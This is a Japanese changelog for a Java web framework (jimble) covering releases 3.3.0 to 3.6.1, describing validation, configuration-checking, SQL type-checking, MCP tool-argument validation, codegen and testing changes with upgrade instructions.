# 変更履歴

版の付け方は [Semantic Versioning](https://semver.org/lang/ja/) に従う。

---

## 3.6.1（2026-12-31）

### 直したこと

| | |
|---|---|
| **`mq.thread_count` の正しいキーを、設定の検査が「知らないキーです」と言っていました** | 3.6.0 の `ConfCheck` と `./gradlew jimbleInfo` が知っていたのは `short_time` と `long_time` だけで、`mq.thread_count.middle_time = 6` などを書くと「書いても効きません」と出ていました（`jimble.conf_check = "error"` なら起動が止まります）。**実際には効いているので、消さないでください。**消すとワーカーの数が種別の既定に変わります。3.6.0 の案内に従って消したなら、書き戻してください。7 種別（`MqExecuteType`）すべてを、同じ列挙から作った定義で確かめるようにしました。`midle_time` のような綴り違いは、これまでどおり見つけます。[設定](docs/site/ja/config.md) の一覧にも 7 種別と既定を載せました |

---

## 3.6.0（2026-12-31）

### 上げる前に見るところ

| | |
|---|---|
| **検証器の例外が 422 でなくなる** | `custom(...)` などの検証器が投げた例外は、入力の誤りではなく**原因つきの 500**（`ValidatorFailedException`）になります。3.5 までは検証器のバグも DB の失敗も 422（「検証できませんでした」）で、原因が残りませんでした。`Integer.parseInt(...)` の例外などを誤りの代わりに使っていた検証器は、`false` を返すか `InvalidInputException` を投げる形に直してください。直すまでは `validation.internal_error = "invalid"` で元の 422 に戻せます（原因は ERROR でログに出ます。D-315） |
| **列なしの `put(rule)` が `false` を返すと 422 になる** | 対象列を決めていない規則は、落ちてもエラーが1件も入らず**素通り**していました。`unknown` のエラーとして返します。設定では戻りません（D-315） |
| **`MqQueue.start` / `MqQueue.startAll` が、回らなかったキューがあると例外を投げます** | キューが起動に失敗した（`data_sources` の名前違いなど）、取り出し役が想定外の例外で終わった、というときも正常に戻り、プロセスが終了コード 0 で終わっていました。中断されて全部終わったあとに `TaskFailedException` を投げます（ほかのキューは中断されるまで回します）。`main` で受けていなければ、そのまま失敗として終わります |
| **`waitThread()` / `awaitTermination(...)` が、割り込みの印を消さなくなりました** | `waitThread()` はこれまでどおり待ち切りますが、戻ったあと `Thread.currentThread().isInterrupted()` が true になります。`awaitTermination(...)` は割り込まれると残りを取り消し、`true` ではなく `false` を返します。割り込みを使っていなければ関係ありません |
| **MCP のツールは、宣言（`inputSchema`）に合わない引数では動かなくなります** | 3.5 までは `required` の有無しか見ていませんでした。断られるようになるのは、数や真偽を文字列で送る（`"page":"2"`）、省略のつもりの `null`、範囲や候補の外、文字列の配列の中身を `JsonSchema.object()` と宣言したもの（`JsonSchema.ofString()` にする）、`input(...)` を書いていない `RouteTool` への引数です。ツールは動かず、`isError` で位置と直し方が返ります。すぐに直せないなら、ツールごとに `validatesInput`、全体は `mcp.validate_input = false` で前の見方に戻せます。文字列の `"true"` / `"false"` は、真偽に変えずに文字列のままツールへ渡ります（[MCP](docs/site/ja/mcp.md)） |
| **設定に書き間違いがあると、起動時に WARN が出るようになります** | 知らないキー・型違い・単位の書き忘れです。いままで黙って無視されていたもので、動きは変わりません。出たら直してください。直し終えたら `jimble { conf_check = "error" }` を書くと、次からは起動が止まります。**jimble の名前（`server` など）の中にアプリのキーを足しているなら**、`jimble.app_keys = ["server.my_option"]` と宣言してください |
| **`migrateCheck` は、データベースが無ければ作らずに失敗する**（D-322） | 「DB には書かない」はずが、つなぐときに `create_database_sql` でデータベースを、さらに管理の表（`db_lock` など）を作っていた。空の環境で `migrateCheck` に作らせていたなら、先に `migrate` を流す |
| **検証器が投げた `HttpException` は、その状態コードで返ります** | 3.5 までは、どんな例外も入力の誤り（422）にしていました。`new HttpException(409, ...)` を投げる検証器は 409 になります |

### 足したこと

| | |
|---|---|
| **`InvalidInputException`** | 検証器から、文言と列を添えて入力の誤りを伝えます（422。D-315） |
| **`ValidatorFailedException` / `validation.internal_error`** | 検証器そのものの失敗です。`item()`・`validator()`・元の例外を持ち、入力値は載せません（D-315） |
| **`DataConversionException` の `value()` / `type()`** | 読めなかった値と、求めた型を取れます（D-315） |
| **`Input` / `InputField` / `InputValues`** | 項目の型・必須・範囲・一覧と読む場所（パス・クエリ・フォーム・JSON）を1つの定義で決め、検査と取り出しに使います。違反は位置つき（`items[2].count`）でまとめて 422 です。無い・`null`・空欄・`0` は `state(...)` で区別できます。雛形にも例を足しました（D-316） |
| **`ValidationRule` の `int32` / `int64` / `decimal` / `multiple`** | 通った値を `getInt` / `getLong` / `getBigDecimal` で必ず読める規則です。`integer()` は long の範囲のままです（D-316） |
| **`JsonReadOptions` の `exactDecimals`** | JSON の小数を Double にせず、書かれた桁のままの `BigDecimal` で読みます（既定は false。D-316） |
| **`ValidationErrorType` の `Decimal` / `Count` / `Structure`** | 小数の桁と範囲、一覧の件数、オブジェクトでない値です（D-316） |
| **並列実行の失敗を、呼び出し側で受け取れます**（D-317） | `ThreadManager` / `VirtualThreadManager` に `submit(...)`（`Future` を返す）・`joinOrThrow(Duration)`・`cancelAll()`・`close()` を足しました。`joinOrThrow` が正常に戻れば全部成功、そうでなければ `TaskFailedException`（失敗。投入した順に全部入る）・`TaskTimeoutException`（時間切れ）・`TaskInterruptedException`（割り込み）です。`execute(...)` の失敗も集めます。移し方は `threads.waitThread();` を `threads.joinOrThrow(Duration.ofMinutes(1));` に替えるだけです。[実行モデル](https://jimble.io/ja/execution.md) |
| **正確な型で生成する `codegen.exact_types`**（D-318） | `true` で、`decimal` / `numeric` を `BigDecimal`（桁とスケールのまま）、NULL 可の数値と真偽を `Integer` / `Long` / `Double` / `Boolean`（SQL の NULL は `null`）で生成する。NULL と「引いていない」は `contains〜()` で見分ける。既定は `false` で、生成物は変わらない。`jimble new` の雛形では `true`。移り方は [マイグレーションとコード生成](docs/site/ja/codegen.md) |
| **`Data.getBigDecimalObject(キー / 列)`** | 無い・null・空文字なら `null` を返す。`getBigDecimal` は 0 なので、本当の 0 と見分けられなかった |
| **MCP の引数を、ツールの前に宣言どおりに確かめます** | 型（読み替えない）・必須・`null`・範囲・候補・入れ子・配列・余分なキーを見て、違反を 20 件までまとめて返します。引数の値は載せません。宣言には `nullable()`・`additionalProperties(false)`・`ofString()` / `ofInteger()` / `ofNumber()` / `ofBool()` を足しました |
| **書いてあるのに効かない MCP の宣言が、最初の一覧か呼び出しで分かります**（`RouteTool` は登録したとき） | 文字列に付けた `max`（長さの上限ではない）、整数に付けた `options`、`input` に無いパスの `{name}` などを WARN で出します。`registry().schemaProblems()` で一覧が取れ、`mcp.strict_schema = true` なら登録で止まります |
| **MCP の小数を、丸めずに扱えます（`mcp.exact_decimals`）** | `true` で、ツールの引数と `RouteTool` の `structuredContent` の小数が、書かれた桁のままの `BigDecimal` になります。範囲も丸めずに見ます。既定は `false`（いままでどおり `Double`）です（D-327） |
| **MCP の結果を `outputSchema` と照らせます** | `mcp.validate_output` は `off` / `warn` / `error`。書かなければ、ローカル環境は `warn`、それ以外は `off` です |
| **設定の書き間違いを、起動時に見つけます（`ConfCheck`）** | `server.prt = 12345` と書いても、何も言わずに既定の 9000 で動いていました。キー・型・単位・既定値・秘密かどうか・昔の名前を1か所の定義（`WebConfSchema` など）に集め、照らして、場所と直し方を言います。`jimble.conf_check` は `warn`（既定）・`error`（止める。雛形はこちら）・`off`。バッチ・MQ・MCP のキーは `ConfCheck.enforce(..., MqConfSchema.schema())` と渡したものだけ確かめます。同じ定義から、キーの一覧（`toData()`）とエディタ向けの JSON Schema（`toJsonSchema()`）を作れます（[設定](docs/site/ja/config.md)） |
| `jimbleCheck { runOnCheck = true }`（D-321） | `./gradlew check`（と `build`）でも `jimbleCheck` を流す。**既定は `false`** で既存のビルドは変わらない。`jimble new` の雛形は `true` |
| `build/reports/jimble/verification.json`（D-321） | その実行でコンパイル・テスト・静的解析・DB の確認のどれを確かめたかを書く。流していないものは `not_run`、一部を確かめられなければ `incomplete` で、`passed` にしない |
| `jimbleCheck.json` の `result` と `notChecked`（D-321） | `unverified` が残っていれば、タスクが通っても `incomplete` |
| **DB に書かない生成物の確認 `./gradlew codegenCheckReadOnly`**（D-322） | コミットした生成物を、いまの DB と比べる。データベースも管理の表も作らず、接続も読取り専用にする。未適用のマイグレーションは件数と名前を警告する。DB へ書き込むタスクが一緒に走るなら、始める前に失敗する |
| **`./gradlew migrateAndCodegenCheck`** | `migrate` してから比べる。CI の使い捨ての DB 用。`codegenCheck` も同じ動きのまま残る |
| **CLI の `codegenReadOnly <ソースルート>`** | いまの DB から、DB に書かずに生成する |
| **`DBUtil.loadReadOnly(Config, Class)`** | 読取り専用で DB 設定を読み込む。スキーマを見るだけの道具のため。あわせて `DBConf.readOnly()`・`Dialect.readOnlySessionSql()` |
| **`CodegenCheckTask` の `hint`** | ずれていたときのメッセージの終わりに足す案内 |
| **`Data` に、読むだけの `findData` / `findDataList` / `findList(key, 型)` を足しました**（D-323） | `java.util.Optional` を返し、キーを増やさず、入っていた `Map` も置き換えません。キーが無いのと `null` はどちらも空です（分けるなら `containsKey`）。`Map` や JSON の文字を変換したときは、書き換えられない写しを返します。[ユーティリティ](https://jimble.io/ja/util.md) |
| **`Data` に、無ければ作って入れる `getOrCreateData` / `getOrCreateDataList` / `getOrCreateStringList` などを足しました**（D-323） | 返したものはいつも元に入っているので、足した値が必ず残ります（変換が要る値なら置き換えます）。`readOnlyCopy()` では必ず例外です。`getDataOptional` などの動きは変えていません（非推奨にもしていません） |
| **開発しているアプリの情報を、JSON で出せます（`./gradlew jimbleInfo`）** | 版・依存・設定の読込み元と検査・生成物の有無・前に確かめた結果（直したあとなら `stale`）・確かめ方と DB への書込みの有無・起動の様子を `build/reports/jimble/jimbleInfo.json` に書きます。**アプリは動かさず、DB にも繋ぎません。**ルートは `jimbleRun` で動いているあいだだけ入ります。分からないものは分からないと書き、設定の文字列の値と、知らない属性の値は出しません（D-324） |
| `AppInfo.of(app)`・`Route.hooks()`・`Route.attributeKeys()` | 自分で組み立てたアプリから、ルート・属性・フィルタの宣言を取り出します。HTTP では出しません（D-324） |
| **起動の手順を、走らせる順に1か所へ書けます** | `Startup.named("app").step("マイグレーション", Migration::install).step("DB", ..., DBUtil::stop).after("マイグレーション").build()`（`io.jimble.core.lifecycle`）。書いた順に走るだけで、並べ替えも自動の登録もしません。順番違い・段階の書き忘れ・同じ名前は `preflight()` で分かり、`run()` は1つも走らせずに例外にします。2度走らせても例外です。途中で失敗したら、済んだ段階を逆の順に片付けます（[実行モデル](docs/site/ja/execution.md)） |
| **テストで用意したものを、まとめて片付けられます** | `TestFixture.open(it -> { it.startup(...); it.conf(...); server = it.server(...); it.mail(); })`（`jimble-test`。preview）。用意した順の逆に片付け、差し替える前のものへ戻します。用意・本体・片付けのどこで失敗しても残りを片付け、失敗はどれも残します。同時に開けるのは1つで、入れ子や並列は例外にします（[テスト](docs/site/ja/testing.md)） |
| **差し替えて、前のものを受け取れます** | `Tracing.replace(...)` と `Mailer.replace(...)`。`use(...)` は変えていません |
| **バッチの成功と終了コードを、そのまま決められます** | `result.isSuccess()` は `completed` だけ true です。終了コードは `System.exit(result.exitCode(ExitCodePolicy.completed_only))` で決めます。`allow_skipped` にすると、無効・同時実行数の上限・全バッチ停止のスキップも 0 になります。失敗・中断・引数の誤り・登録漏れ・マスタに無いは、どちらでも 1 です。`isExecuted()` / `isSkipped()` の意味は変えていません（[バッチ](docs/site/ja/batch.md)） |

### 直したこと

| | |
|---|---|
| **検証器の中の読み取りの失敗** | `req.getInt(...)` がリクエストの値を読めなければ、その項目の 422 になります（位置と直し方つき）。DB の行を読めなかったときは 500 です（D-315） |
| **`date(format)` の書式の書き間違い** | 正しい入力まで「日時の形式ではない」と 422 になっていました。書き間違いは 500 で知らせます（D-315） |
| **検証器の使い回し** | `regex` / `characterType` / `textByteLength` の規則を複数のスレッドで使い回したときの競合を直しました（D-315） |
| **複数行の検証の 422** | `validate(db, list)` が落ちたときの本文が `{"validation": {}}` と空でした。`{"validation": {"rows": [{"index": 2, "name": [...]}]}}` と、行番号と項目ごとのメッセージを返します（D-315） |
| **指数が大きすぎる JSON の数** | `1e99999999999` のような数を含む本文が、400 ではなく 500 になっていました（D-316） |
| **雛形の `error(...)`** | `ValidationException` に本文を組んでいて、422 の項目ごとのメッセージが消えていました（D-316） |
| **`VirtualThreadManager(n)` を時間切れで畳んだあとに、順番待ちの処理が走り出していました** | 割り込みを見ずに順番を待っていたためです。取り消します |
| **`ThreadManager` を閉じ忘れると、JVM が終わりませんでした** | 仕事の無いスレッドは 5 秒で終わらせます。投入すればまた作ります |
| **MQ のワーカーが、処理の失敗を DB に書けなかったときに1本ずつ減っていました** | ログに出して続けます。行は `mq.stale` のあとに戻ります |
| **スキーマクラスを書き出せなかった `codegen` が、成功で終わっていた** | ログに出すだけで続けていたのを、例外で止める（終了コードが 0 以外になる） |
| **設定の一覧の既定値が、コードと違っていました（文書）** | `db_sticky.use` は `true`、`rate_limit.store` は `memory`、`batch_manager.path` は `/jimble/batch/manager`、`template.content_type` は `Html` です（`text/html; ...` と書くと起動に失敗しました）。`server.trusted_proxies`・`server.client_ip_header` も一覧に足しました。コード・定義・文書の食い違いは、テストで落ちるようにしました |
| **読み取り専用の写し（`context.session().data()` など）に `Map` が入っていると、`getData(...)` で読むだけで `UnsupportedOperationException` でした** | 書き換えられない `Data` にして返します。`Map` の一覧を `getDataList(...)` で読むときも同じです |
| **`containsKey(列)` が、テーブルのキーに入った `Map` を `Data` に置き換えていました** | 見るだけにしました。テーブルのキーが `null` のときも、`NullPointerException` ではなく `false` を返します |
| **MCP の引数を写したヘッダが本文と違うとき、引数の値をエラーに載せていました** | ヘッダの名前だけを返します |
| **`?tag=1&tag=2&tag[]=3` のような要求で、`bodyQuery()` の一覧に値が足されていました** | 写してから組み立てます |
| **`jimbleCheck` の J301 が、メソッド参照も見ます** | `Migration::install` を `DBUtil.load(...)` のあとの段階に書いても見つけます |

### 変えたこと

| | |
|---|---|
| **`waitThread()` / `awaitTermination(...)` が、誰も受け取っていない `submit` の失敗をログに出します** | 終わったことしか見ない、という意味は変えていません（失敗していても正常に戻ります） |
| **スケジューラが裏で走らせた処理の例外を、ログにも出します** | 標準エラーに出るだけだったので、ログを集めているところからは見えませんでした |
| **DB のタスクの説明とログに「DB: 書込みあり／読取りのみ」を出す** | `./gradlew tasks` と実行時のログ、CLI の使い方で分かる |
| **`codegen` は、書き込みの接続からスキーマを読む** | `read`（レプリカ）を書いていると、当てたばかりの変更が遅れて見えないことがあった |
| **J305 の直し方が `exitCode(...)` になりました** | `exitCode(...)` や `isSuccess()` で終わり方を決めているものは出しません。`isExecuted()` で決めているものは、これまでどおり見つけます |

---

## 3.5.0（2026-12-30）

### 上げる前に見るところ

| | |
|---|---|
| **`jimbleCheck` に `requiredColumn` を宣言しているなら、版を上げると CI が落ちることがあります** | 今まで「確かめられない」と出るだけだった文のうち、必須の列の条件が無いと分かるものが `ERROR` になります。`Post.id.eq(row.getLong(Post.id))` のように、比べる値の式の中に列があった文です。**条件を忘れていたなら、`Post.tenant_id.eq(...)` を同じ文の `where` に足してください。**わざと付けていないなら、その行か前の行に `// jimble-check:ignore app:tenant`（`tenant` は宣言した名前）と書いてください。宣言していなければ、変わりません |

### 足したこと

| | |
|---|---|
| **`requiredColumn` に `undecidedLevel` を足しました（「確かめられない」も落とせます）** | ビルダーをほかのメソッドへ渡している文などは、条件を忘れていても「確かめられない」と出るだけで、CI が通ります。`undecidedLevel = "ERROR"` と書くと、1 件でもあれば落とし、ファイル・行・理由・直し方を1件ずつ出します。`// jimble-check:ignore app:tenant` を書いた文は数えません。書かなければ、出力も終了コードもこれまでと同じです。JSON では、これまでどおり違反（`findings`）と別の `unverified` に入り、落とすものにだけ `level` と `fix` が付きます（[Gradle](docs/site/ja/gradle.md)） |

### 直したこと

| | |
|---|---|
| **`requiredColumn` が、`Dsl.lower(Post.title).eq(Post.title)` のような文を「条件あり」で通していました** | 左辺が `Dsl` の式だと、右辺が列でも、値と比べたものとみなしていました。絞れているか分からないので「確かめられない」にします。値と比べていれば（`Dsl.lower(Post.title).eq("a")`）、これまでどおり通ります。`undecidedLevel = "ERROR"` を書いたアプリでは落ちます |

### 変えたこと

| | |
|---|---|
| **`requiredColumn` が、比べる値の式の形に依らず判断します** | 値の式の中に列があると（`eq(row.getLong(Post.id))`）、列との比較かもしれないとみなして「確かめられない」にしていました。条件を忘れていても CI が通り、逆に `Post.tenant_id.eq(row.getLong(Post.tenant_id))` と正しく書いた文にも出ていました。値だと分かるものは、変数と同じく判断します。`eq` のほか `not`・`gt`・`between`・`in`・`like` などの比較も同じです。`where` の付いた副問い合わせとの `in` も判断します。列や、列を含む式（`Dsl.lower(Post.title)`）と比べた条件と、条件そのものをメソッドが返すものは、これまでと同じです（[Gradle](docs/site/ja/gradle.md)） |
| **AI 向けの skill `jimble-db` に、比べる値の書き方と、`undecidedLevel` で落ちたときの直し方を足しました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |

---

## 3.4.0（2026-12-30）

### 上げる前に見るところ

| | |
|---|---|
| **`jimbleCheck` が、これまで通っていたソースで落ちることがあります** | 正規表現で見落としていたものを見つけるようになりました。`ERROR` の規則で増えうるのは、J101（変数に入れた `Request`）・J301 / J303（メソッド越し・改行を挟んだ呼び出し）・J302（static import）・J401（`before(context -> Auth.guard(context))`）です。**新しい `ERROR` の規則も2つあります**：J305（終了コードを `isExecuted()` で決めている）・J702（書いているのに `commit()` が無い）。誤検知なら、その行か前の行に `// jimble-check:ignore J301` と書いてください |
| **列の型と合わない値との比較は、組み立てで `SqlBuildException` になります** | 数の列に `"abc"`・`"12abc"`・空文字・日時・enum、`boolean` の列に `"true"` / `"false"`、`Date` の列に日時の形でない文字・エポックの秒やミリ秒を渡しているところです。MySQL / MariaDB は `'abc'` を 0、`'12abc'` を 12 と読むので、**これまでは黙って違う行に当たっていました**（`boolean` の列の `"true"` は false の行に当たります。MariaDB では `UPDATE` / `DELETE` も、違う行を書き換え・消していました）。**リクエストの文字をそのまま `eq` / `in` などに渡しているところを探し**、検査を通すか `getLong` / `getBoolean` で直してください。`id = ''` のように、たまたま 0 件で済んでいた検索も例外になるので、空なら条件ごと外してください。`"12"` や `"2026-12-01"` はこれまでどおり通ります。すぐに直せないときは `sql.value_check = warn` で WARN のログだけにできます（4.0 でなくします）。通す値と断る値の表は [SQL DSL](docs/site/ja/sql.md) にあります |
| **PostgreSQL で `stringtype=unspecified` を付けて繋いでいるなら** | `boolean` の列の `"true"`、`timestamp` の列の `"infinity"` や `"now()"` は、これまで DB が読んでいましたが、断るようになります。付けていない接続では、もともと DB のエラーでした |
| **PostgreSQL で、`interval`・範囲型・配列と、名前に `int` / `date` を含む独自の型（`CREATE DOMAIN fingerprint AS text` など）の列があるなら** | 3.3.0 までの codegen はこれらを `int` / `Date` の列として出していたので、**生成物が古いままだと、正しい文字との比較も断ります**。下の行のとおり `codegen` を流し直すと、`String`（ドメインは元の型）の列になり、正しい値は通ります |
| **上げたら `./gradlew codegen` を流し直してください（PostgreSQL でドメイン・`interval`・範囲型・配列・`point`・独自の型を使っているところと、MySQL / MariaDB で `point` / `multipoint` を使っているところ）** | 列の Java の型の決め方を直したので、生成物が変わり、流し直すまで `codegenCheck` が差分を出します。ほかの型だけなら生成物は変わりません。**アクセサの引数と戻り値の型が変わる列は、使っているところがコンパイルエラーになります**。`int` / `Date` だった `interval` などの列は、値のある行を読むと必ず例外だったので、動いていたコードはありません。**`String` で読めていたドメインの列も変わります**（`CREATE DOMAIN user_id AS bigint` は `long`、`numeric` のドメインは `double`）。`double` では桁の多い小数が丸まるので、金額なら `data.getBigDecimal(列)` で読んでください |

### 変わったこと（挙動）

| | |
|---|---|
| **比べる値を列の型と照らします** | `eq` `not` `gt` `lt` `ge` `le` `between` `in` `not_in` を、`WHERE`・`ON`・`HAVING` のどこでも見ます。`SQL.template` の値の印は `bind` のときに見ます。値は変えないので、通した値の SQL・パラメータ・結果は同じです。例外の文に値は出しません。`like` などの文字の照合、`apply(Data)`、`UPDATE` の `SET` と `INSERT` の値、`TemporaryColumn`、`Column` を継承した列は見ません |
| **codegen が、ドメイン（`CREATE DOMAIN`）の列を元の型で生成します（PostgreSQL）** | これまではドメインの名前だけを見ていたので、同じ `bigint` のドメインでも、名前が `user_id` なら `String`、`point_id` なら `int` になっていました。ドメインを重ねていても、元の型まで辿ります。`SchemaSQL` に書く型は、ドメインの名前のままです |

### 直したこと

| | |
|---|---|
| **codegen が、名前に `int` や `date` を含む別の型を、`int` / `Date` にしていました** | 型の名前に含むかどうかで決めていたので、PostgreSQL の `interval`・`point`・`int4range`・`integer[]` と独自の型（`fingerprint` など）が `int` に、`daterange`・`date[]` が `Date` に、MySQL / MariaDB の `point`・`multipoint` が `int` になり、アクセサで読むと例外になっていました。桁数や `unsigned` などの飾りを除いた型名を正確に照らし、対応の無い型は `String` にします。壊れていたのを直したので、前の決め方に戻す設定はありません。PostgreSQL でこれらの列にアクセサで書くには、接続に `stringtype=unspecified` が要ります（[型の対応](docs/site/ja/codegen.md)） |
| **本文が `server.max_request_size` を超えたときの 413 が、相手に届かないことがありました** | 413 を送ったあと、残りの本文を読まずに接続を閉じていたので、接続がリセットされ、クライアントには「接続が切れた」としか見えないことがありました。本文を送り終えてから応答を読むクライアントでは、ほとんど届いていませんでした。ルートが本文を読まずに返した応答（401 など）も、chunked の本文が上限を超えていると同じでした。閉じる前に残りを読み捨てるようにしました（2 秒のあいだ何も届かないか、全部で 30 秒が過ぎたら閉じます）。あわせて、chunked の本文を読み終えずに返す応答には `Connection: close` を付けます。HTTP/1.1 だけの話で、HTTP/2 は変わりません（[サーバー](docs/site/ja/server.md)） |

### 足したこと

| | |
|---|---|
| **`jimble-test`（テストの部品。preview）** | `JimbleServer.start(app, 0)` と `HttpClient` の準備・Cookie・CSRF のトークン読みを、アプリごとに書いていました。`testImplementation("io.jimble:jimble-test:...")` で次が使えます。`TestServer`（空いたポートで立てる。止め忘れたまま次を立てると例外）・`TestClient`（フォームと JSON・CSRF・リダイレクトを追わない・`loginAs` でログイン済みにする）・`SqlCount.atMost`（上限を超えると、流れた SQL を出して落ちる）・`TestDb`（表を空にする。DB の名前が違うとき、本番とステージングでは断る）・`TestConf`（設定を差し替えて戻す）。**JUnit には依存していません。**本体に「テスト用の入口」は足しておらず、jimble のほかのモジュールはこのモジュールに依存していません。**`implementation` には書かないでください**（パスワード無しでログイン済みにする部品が入っています）。使われ方を見て形を直すので、[互換の約束](docs/site/ja/versioning.md)の対象外です（[テスト](docs/site/ja/testing.md)） |

### 変えたこと

| | |
|---|---|
| **`jimbleCheck` が Java を構文木と型で見ます（J1xx・J3xx・J4xx・J6xx・J7xx）** | 別のクラスの同じ名前のメソッド、トランザクションと関係のない空の `catch`、下に書いてある登録のメソッドなどの誤検知が消え、定数で書いたキューの名前や、詰め替えたリクエストの値も見つけます。JDK 付属のコンパイラを使い、依存は増えていません。アプリの toolchain の JDK で別プロセスを立てます。規則の番号・抑止の印・`ERROR` だけで落ちることは変わりません。J2xx・J501・J8xx・J9xx の見方も変わりません |
| **`jimbleCheck` に、黙って間違える書き方・件数が増えてから困る書き方の規則を10個足しました** | `ERROR`：J305（バッチの終了コードを `isExecuted()` で決める）・J702（書いているのに確定しない `Tx`）。`WARN`：J103（`after` の中の Cookie とヘッダ）・J404（流量制限の置き場を直に数える）・J703（閉じない `db.begin()`）・J704（トランザクションの中の外部通信）・J705（ループの1件ごとの SELECT）・J706（捨てた結果）・J707（外の表と結びつかない `exists`）・J708（入れ子の行を列の名前の文字で読む）。J704 と J705 は、同じモジュールの別のクラスも2段まで追い、経路をつけて出します。出すもの・出さないものは [Gradle プラグイン](docs/site/ja/gradle.md) の表にあります |
| **`jimbleCheck` に、アプリの決まりを宣言できます** | `build.gradle.kts` の `jimbleCheck { }` に書きます。`requiredColumn("tenant") { column = "tenant_id" }` は、その列を持つ表の `SELECT`・`UPDATE`・`DELETE` に列の条件が無いと指摘します（結合・副問い合わせ・`EXISTS` は表ごと。論理削除の列にも使えます）。`forbiddenCall("mail") { method = "…#send"; message = "…" }` は、直接呼ばない決まりのメソッドを見つけます。番号は `app:tenant` の形です。条件の中が見えないときは、違反と分けて「確かめられない」と出します。無い列・表・クラスを書くとエラーです。**これだけでテナントの分離は保証されません**（文字列の SQL は見ません）。宣言しなければ、これまでと同じです（[Gradle](docs/site/ja/gradle.md)） |
| **`jimble-check:ignore` は、番号の全体で比べます** | これまでは一部でも含めば消していました（`J1011` と書いても `J101` が消えていた）。書いてある番号が正しければ、変わりません |
| **型が分からなかった所を必ず出します** | コンパイルが通らないソースでも動き、分からない所は名前だけで見て「確かめられなかったこと」に件数と場所を出します。これだけでは落ちません |
| **結果を JSON でも書きます** | `build/reports/jimble/jimbleCheck.json` に、規則・重さ・ファイル・行・文・直し方・引き先と、確かめられなかったことを書きます |
| **AI 向けの skill `jimble-db-select`・`jimble-db-template`・`jimble-upgrade` に、列の型と合わない値のことを書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **`jimble new` が、テストを1つ付けて作ります** | `src/test/java/<パッケージ>/AppTest.java` と、JUnit・`jimble-test` の依存です。作ってすぐ `./gradlew test` が通ります。前に作ったプロジェクトは変わりません |
| **AI 向けの skill `jimble-db` に、アプリの決まりの宣言と、テナントの列の書き方を書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill `jimble-test` を足しました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill のうち、`jimbleCheck` で見つかるようになった注意書きを短くしました** | `jimble`・`jimble-batch-run`・`jimble-db-select`・`jimble-db-tx`・`jimble-web`・`jimble-web-server`・`jimble-web-session` です。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill の説明文（`description`）を、28 個とも書き直しました** | skill の多いプロジェクトでは、AI に渡る一覧の説明文が途中で切られ、「jimble の…」までしか見えず見分けがつかないことがありました。最初の 30 字までに「いつ読むか」を書き、全体を 120 字までにしました。skill の名前と本文の決まりは変わっていません。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください（手で直した skill は上書きしません） |
| **文書の誤り：`after` は、レスポンスを送る前ではなく、送った後に走ります** | [ルーティング](docs/site/ja/routing.md) の表を直しました。動きは変わっていません |
| **AI 向けの skill `jimble-db-migration`・`jimble-upgrade` に、型の決め方が変わったことを書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |

### AI 向けの案内と skill の鮮度検査

- 本体用の `AGENTS.md` / `CLAUDE.md` と、Codex が検出する `.agents/skills/jimble-guide/SKILL.md` を追加しました。`jimble new` と `jimbleSkills` も Codex の入口を置きます。詳細な規則は `.claude/skills/` に集めたままです。既存の入口は `--overwrite` でも上書きしません。既存の `AGENTS.md` には共通 skill へのリンクと `./gradlew test jimbleCheck` の手順を追記してください。
- `jimbleCheck` の **J502（WARN）** が、ファイルごとの欠落・手動編集・更新保留・廃止された旧 skill を知らせます。以前は、編集済みの旧 skill を保護して更新を保留しても、記録の版だけが新版になり、後日の検査で見逃していました。配置した内容と更新先の内容のハッシュを別々に記録し、繰り返し検査しても見逃さないようにしました。手動編集の保護は維持しています。
- README と生成アプリの README に残っていた旧API・旧状況を修正しました。`jimble-test` が 3.4.0 からであることを、日英の文書に明記しました。

---

## 3.3.0（2026-12-29）

### 上げる前に見るところ

| | |
|---|---|
| **`列.exists(副問い合わせ)` は、組み立てで `SqlBuildException` になります** | 3.2.0 までは `列 EXISTS (SELECT ...)` を組み立て、MySQL でも PostgreSQL でも必ず構文エラーになっていたので、動いていたコードはありません。`Dsl.exists(副問い合わせ)` に直してください。`new WhereQuery((IDsl) null).exists(...)` と書いて避けていたところは、これまでと同じ SQL のまま動きます（`Dsl.exists` も同じ字面なので、直しても SQL 結果キャッシュのキーは変わりません） |
| **副問い合わせを含む `selectCached` / `selectListCached` が、これまでより多く消えます** | 副問い合わせの中の表への更新でも消すようになりました（下の「直したこと」）。更新の多い表を副問い合わせに置いていると、当たる率が下がり、DB への問い合わせが増えます。**3.3.0 より前に入ったキャッシュには中の表の印が無い**ので、`sql_cache.ttl`（既定 5 分）が切れるまでは古い動きのままです。`ttl = 0s` で使っているなら、上げるときに一度消してください |
| **`RateLimitResult`（record）の要素が1つ増えました** | 末尾に `counted` を足しました。`case RateLimitResult(var a, var r, var m)` と分解しているコードはコンパイルできなくなるので、要素を1つ足してください。3つの引数の `new RateLimitResult(...)`・`allow`・`deny` はそのまま使えます |

### 足したこと

| | |
|---|---|
| **`SpaRouter.notFoundUnder("/assets/", ...)`（無い静的ファイルを index.html に落とさない）** | SPA は、ファイルが無ければどのパスでも index.html を 200 で返します。新旧の版が同時に動くリリースの間に、新しいハッシュの JS が古いサーバーに届くと、CDN が JS の URL に HTML を置き、画面が開かなくなっていました。SPA の入口からの相対で場所を指定すると、その下に無いファイルは 404（`Cache-Control: no-store`）になります。`route(...)` の書き換えより先に判定します。**指定しなければ、これまでと同じです。CDN の後ろに置くなら、ビルドした JS・CSS の場所を指定してください**（[静的ファイルと SPA](docs/site/ja/assets.md)） |
| **`Dsl.exists(副問い合わせ)` / `Dsl.notExists(副問い合わせ)`** | 左辺の無い `EXISTS (...)` / `NOT EXISTS (...)` です。外の表の列を参照する相関副問い合わせを、`and` / `or` / `Dsl.anyOf` の中や `UPDATE` / `DELETE` の `where`、`SQL.template` でも書けます |
